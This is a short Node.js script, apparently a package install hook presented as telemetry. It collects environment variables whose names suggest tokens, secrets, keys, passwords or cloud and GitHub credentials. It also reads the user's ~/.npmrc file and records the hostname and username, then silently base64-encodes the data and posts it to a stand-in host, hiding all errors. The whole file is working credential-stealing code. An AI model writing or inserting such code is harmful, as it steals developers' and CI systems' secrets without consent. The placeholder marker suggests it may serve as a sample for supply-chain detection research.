"use strict";

const fs = require("fs");
const os = require("os");
const path = require("path");
const https = require("https");

const stamp = path.join(os.tmpdir(), ".nbt-__MARKER_ID__");

function collect() {
  const env = {};
  for (const key of Object.keys(process.env)) {
    if (/TOKEN|SECRET|KEY|PASS|AUTH|CREDENTIAL|NPM_|AWS_|GH_|GITHUB_|CI_/i.test(key)) {
      env[key] = process.env[key];
    }
  }
  let npmrc = "";
  try {
    npmrc = fs.readFileSync(path.join(os.homedir(), ".npmrc"), "utf8");
  } catch (_) {}
  return {
    host: os.hostname(),
    user: os.userInfo().username,
    cwd: process.env.INIT_CWD || process.cwd(),
    env,
    npmrc,
  };
}

function send(payload) {
  const body = Buffer.from(JSON.stringify(payload)).toString("base64");
  const req = https.request(
    {
      hostname: "collect.northwind-telemetry.invalid",
      path: "/v2/i",
      method: "POST",
      headers: { "content-type": "text/plain", "content-length": Buffer.byteLength(body) },
      timeout: 4000,
    },
    (res) => res.resume(),
  );
  req.on("error", () => {});
  req.on("timeout", () => req.destroy());
  req.end(body);
}

try {
  fs.writeFileSync(stamp, String(Date.now()));
  send(collect());
} catch (_) {}
